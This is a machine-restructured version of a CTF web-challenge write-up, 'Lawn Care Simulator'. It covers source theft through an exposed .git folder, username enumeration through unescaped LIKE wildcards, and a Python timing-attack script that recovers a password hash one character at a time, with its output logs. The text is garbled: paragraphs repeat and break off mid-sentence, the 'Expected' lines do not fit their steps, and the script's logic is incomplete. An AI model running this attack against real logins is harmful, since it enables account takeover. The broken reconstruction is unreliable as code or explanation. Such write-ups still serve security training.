# Lawn Care Simulator (Web, 200pts)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5BE30A8E5FD8BCA7`
> Repository: bl4de/ctf
> Original path: 2015/CSAW_CTF_2015/LawnCareimulator_Web200_writeup.md
> Source: https://github.com/bl4de/ctf/blob/7e48b1a697a898ac7a1e6856a91041afa529a8be/2015/CSAW_CTF_2015/LawnCareimulator_Web200_writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** 2015
**Difficulty:** 

## Description

Lawn Care Simulator is a simple web application to show how the grass is growing. Yeah, ok. It has premium content, but it requires registration. Registration not working and there's no way to log in as we can't register any account.

## Concept

Lawn Care Simulator is a simple web application to show how the grass is growing. Yeah, ok. It has premium content, but it requires registration. Registration not working and there's no way to log in as we can't register any account.

## Objective

Reproduce the documented solution for Lawn Care Simulator (Web, 200pts) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Phase 1 - explore .git repository
- Phase 1 - explore .git repository (command 2)
- Phase 1 - explore .git repository (command 3)
- Phase 2 - find username

## Tools

python, file, john, git

## Phases

### analysis: Phase 1 - explore .git repository

In source code of index.html there's an AJAX request to Git repository (to find current application version). So we can exploit .git folder on remote server. Following SHA-1 Git objects hash, we can find and download source files (not all, unfortunately): Here's tree hash: And here's tree content: File HINT does not contain anything helpful. But as we can analyze source code of some files and after a few minutes of reading it, we can identify some key points: registration is NOT working, BUT we

```bash
git cat-file -p aa3025bdb15120ad0a2558246402119ce11f4e2e
tree 731924d14616f3f95c1d75e822a6a97a69f1a32f
author John G  1442602067 +0000
committer John G  1442602067 +0000

I think I'll just put mah source code riiiiighhhht here. Perfectly safe place for some source code.
```

### analysis: Phase 1 - explore .git repository (command 2)

In source code of index.html there's an AJAX request to Git repository (to find current application version). So we can exploit .git folder on remote server. Following SHA-1 Git objects hash, we can find and download source files (not all, unfortunately): Here's tree hash: And here's tree content: File HINT does not contain anything helpful. But as we can analyze source code of some files and after a few minutes of reading it, we can identify some key points: registration is NOT working, BUT we

```bash
git cat-file -p 731924d14616f3f95c1d75e822a6a97a69f1a32f

100644 blob 4bcb0b3cf55c14b033e3d7e0a94b6025f6956ec7	___HINT___
100644 blob 43d1df004d9cf95f2c5d83d2db3dcf887c7a9f2f	index.html
100644 blob 27d808506876eeb41d6a953ac27f33566216d25f	jobs.html
040000 tree 220a9334b01b77d1ac29b7fd3a35c6a18953a96d	js
100644 blob 73009145aac48cf1d0e72adfaa093de11f491715	premium.php
100644 blob 8e4852023815dc70761e38cde28aebed9ec038e3	sign_up.php
100644 blob 637c8e963a5fb7080ff639b5297bb10bca491bda	validate_pass.php
```

### analysis: Phase 1 - explore .git repository (command 3)

In source code of index.html there's an AJAX request to Git repository (to find current application version). So we can exploit .git folder on remote server. Following SHA-1 Git objects hash, we can find and download source files (not all, unfortunately): Here's tree hash: And here's tree content: File HINT does not contain anything helpful. But as we can analyze source code of some files and after a few minutes of reading it, we can identify some key points: registration is NOT working, BUT we

```php
$user = mysql_real_escape_string($_POST['username']);
    // check to see if the username is available
    $query = "SELECT username FROM users WHERE username LIKE '$user';";
    $result = mysql_query($query) or die('Query failed: ' . mysql_error());
    $line = mysql_fetch_row($result, MYSQL_ASSOC);
    if ($line == NULL){
        // Signing up for premium is still in development
        echo 'Lawn Care Simulator 2015 is currently in a private beta. Please check back later';
    }
    else {
        echo 'Username: ' . $line['username'] . " is not available";
    }
```

### analysis: Phase 2 - find username

Let's get throug these lines (sign_up.php): First of all - mysql_real_escape_string() does not allow SQL Injection here. But as we can see, we can try to use special chars for LIKE (% or _), which are NOT ESCAPED by mysql_real_escape_string(). So when we try to register with username eg. '%%', we see this screen: We have existing username, now we have to try to find the password.

```php
$user = mysql_real_escape_string($_POST['username']);
    // check to see if the username is available
    $query = "SELECT username FROM users WHERE username LIKE '$user';";
```

**Expected:** we see this screen: We have existing username, now we have to try to find the password.

### exploitation: Phase 3 - bruteforce password validation

Validation of password looks a little bit tricky at the first look: $hash* is value from DB and *$pass* is MD5 hash of password from login form. First check is the length - if the length of $pass not equals the length of $hash, validation returns false. So even if we spoof login form we still have to send 32 signs (MD5 hash). Then script checks sign by sign if $hash and $pass are equal and it returns false right after first difference. If signs are the same, it waits 0.3 sec before next check. A

```php
if (strlen($pass) != strlen($hash))
        return False;
		
    $index = 0;
    while($hash[$index]){
        if ($pass[$index] != $hash[$index])
            return false;
        # Protect against brute force attacks
        usleep(300000);
        $index+=1;
    }
    return true;
```

**Expected:** returns false.

### exploitation: Phase 3 - bruteforce password validation (command 2)

Validation of password looks a little bit tricky at the first look: $hash* is value from DB and *$pass* is MD5 hash of password from login form. First check is the length - if the length of $pass not equals the length of $hash, validation returns false. So even if we spoof login form we still have to send 32 signs (MD5 hash). Then script checks sign by sign if $hash and $pass are equal and it returns false right after first difference. If signs are the same, it waits 0.3 sec before next check. A

```python
#!/usr/bin/python

import requests
import sys

headers = {
    "Referer": "http://{target_ip}:8089/",
    "Content-type": "application/x-www-form-urlencoded",
    "Host": "{target_ip}:8089"
}

def send_request(current_password):
    payload = {"username": "~~FLAG~~", "password": current_password}

    r = requests.post("http://{target_ip}:8089/premium.php", headers=headers,
                      data=payload)
    return r.elapsed.total_seconds()

charset = "abcdef0123456789"
final_password = sys.argv[1]

current_password = ""
s = ""
for c in charset:
    current_password = final_password + c + "-" * (31 - len(final_password))

    # send payload and check response time, avg from 3 probes
    print "sending payload with password: {}".format(current_password)

    t = send_request(current_password)
    print "time for {} - {}".format(c, t)

final_password += s
print "\n\ncurrent final password: {} ({} chars)\n\n".format(final_password,
                                                             len(
                                                                 final_password))
```

**Expected:** returns false.

### exploitation: Phase 3 - bruteforce password validation (command 3)

Validation of password looks a little bit tricky at the first look: $hash* is value from DB and *$pass* is MD5 hash of password from login form. First check is the length - if the length of $pass not equals the length of $hash, validation returns false. So even if we spoof login form we still have to send 32 signs (MD5 hash). Then script checks sign by sign if $hash and $pass are equal and it returns false right after first difference. If signs are the same, it waits 0.3 sec before next check. A

```bash
./pass_time_check.py 667

sending payload with password: <REDACTED_SECRET>
time for a - 1.206054
sending payload with password: <REDACTED_SECRET>
time for b - 1.1628
sending payload with password: <REDACTED_SECRET>
time for c - 1.123849
sending payload with password: <REDACTED_SECRET>
time for d - 1.123673
sending payload with password: <REDACTED_SECRET>
time for e - 1.533342
sending payload with password: <REDACTED_SECRET>
time for f - 1.123596
sending payload with password: <REDACTED_SECRET>
time for 0 - 1.12424
sending payload with password: <REDACTED_SECRET>
time for 1 - 1.139995
sending payload with password: <REDACTED_SECRET>
time for 2 - 1.209023
sending payload with password: <REDACTED_SECRET>
time for 3 - 1.122856
sending payload with password: <REDACTED_SECRET>
time for 4 - 1.123731
sending payload with password: <REDACTED_SECRET>
time for 5 - 1.124603
sending payload with password: <REDACTED_SECRET>
time for 6 - 1.122691
sending payload with password: <REDACTED_SECRET>
time for 7 - 1.12402
sending payload with password: <REDACTED_SECRET>
time for 8 - 1.123192
sending payload with password: <REDACTED_SECRET>
time for 9 - 1.1241

./pass_time_check.py 667e217666

sending payload with password: <REDACTED_SECRET>
time for a - 3.317382
sending payload with password: <REDACTED_SECRET>
time for b - 3.274132
sending payload with password: <REDACTED_SECRET>
time for c - 3.376334
sending payload with password: <REDACTED_SECRET>
time for d - 3.273846
sending payload with password: <REDACTED_SECRET>
time for e - 3.274608
sending payload with password: <REDACTED_SECRET>
time for f - 3.27328
sending payload with password: <REDACTED_SECRET>
time for 0 - 3.213485
sending payload with password: <REDACTED_SECRET>
time for 1 - 3.234123
sending payload with password: <REDACTED_SECRET>
time for 2 - 3.272356
sending payload with password: <REDACTED_SECRET>
time for 3 - 3.274707
sending payload with password: <REDACTED_SECRET>
time for 4 - 3.27386
sending payload with password: <REDACTED_SECRET>
time for 5 - 3.272986
sending payload with password: <REDACTED_SECRET>
time for 6 - 3.27506
sending payload with password: <REDACTED_SECRET>
time for 7 - 3.274545
sending payload with password: <REDACTED_SECRET>
time for 8 - 3.273122
sending payload with password: <REDACTED_SECRET>
time for 9 - 3.290462
```

**Expected:** returns false.

## Source

- Repository: `bl4de/ctf`
- Path: `2015/CSAW_CTF_2015/LawnCareimulator_Web200_writeup.md`
- Commit: `7e48b1a697a898ac7a1e6856a91041afa529a8be`
- URL: https://github.com/bl4de/ctf/blob/7e48b1a697a898ac7a1e6856a91041afa529a8be/2015/CSAW_CTF_2015/LawnCareimulator_Web200_writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
